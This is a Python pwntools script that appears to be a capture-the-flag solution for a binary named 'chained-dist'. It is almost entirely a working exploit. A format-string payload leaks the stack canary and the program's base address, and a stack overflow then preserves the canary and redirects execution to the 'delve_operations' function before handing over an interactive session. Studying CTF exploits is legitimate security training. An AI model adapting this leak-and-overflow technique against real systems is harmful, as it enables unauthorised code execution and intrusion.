from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chained-dist"
exe = ELF(_path)
context.arch = 'amd64'

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return process(_path)

def p(_data):
    return p64(_data, endian = 'little')

def _log(_str, _data):
    print(f"{_str}: {hex(_data)}")

chall = conn()

def check():
    chall.interactive()
    exit()

def _leak():
    return int(chall.recvuntil(b'|')[:-1], 16)

def main():
    payload = b'|%35$p|%37$p|'
    chall.sendlineafter(b'> ', payload)
    chall.recvuntil(b'|')
    _canary = _leak()
    exe.address = _leak() - 0x1465
    _log("Canary", _canary)
    _log("Base", exe.address)
    chall.sendlineafter(b'details: ', b'malicious_binary')
    payload = b'a' * 0x198 + p(_canary) + p(exe.address + 0x4800) + p(exe.sym['delve_operations'])
    chall.sendlineafter(b'operations:', payload)
    check()

if __name__ == "__main__":
    main()
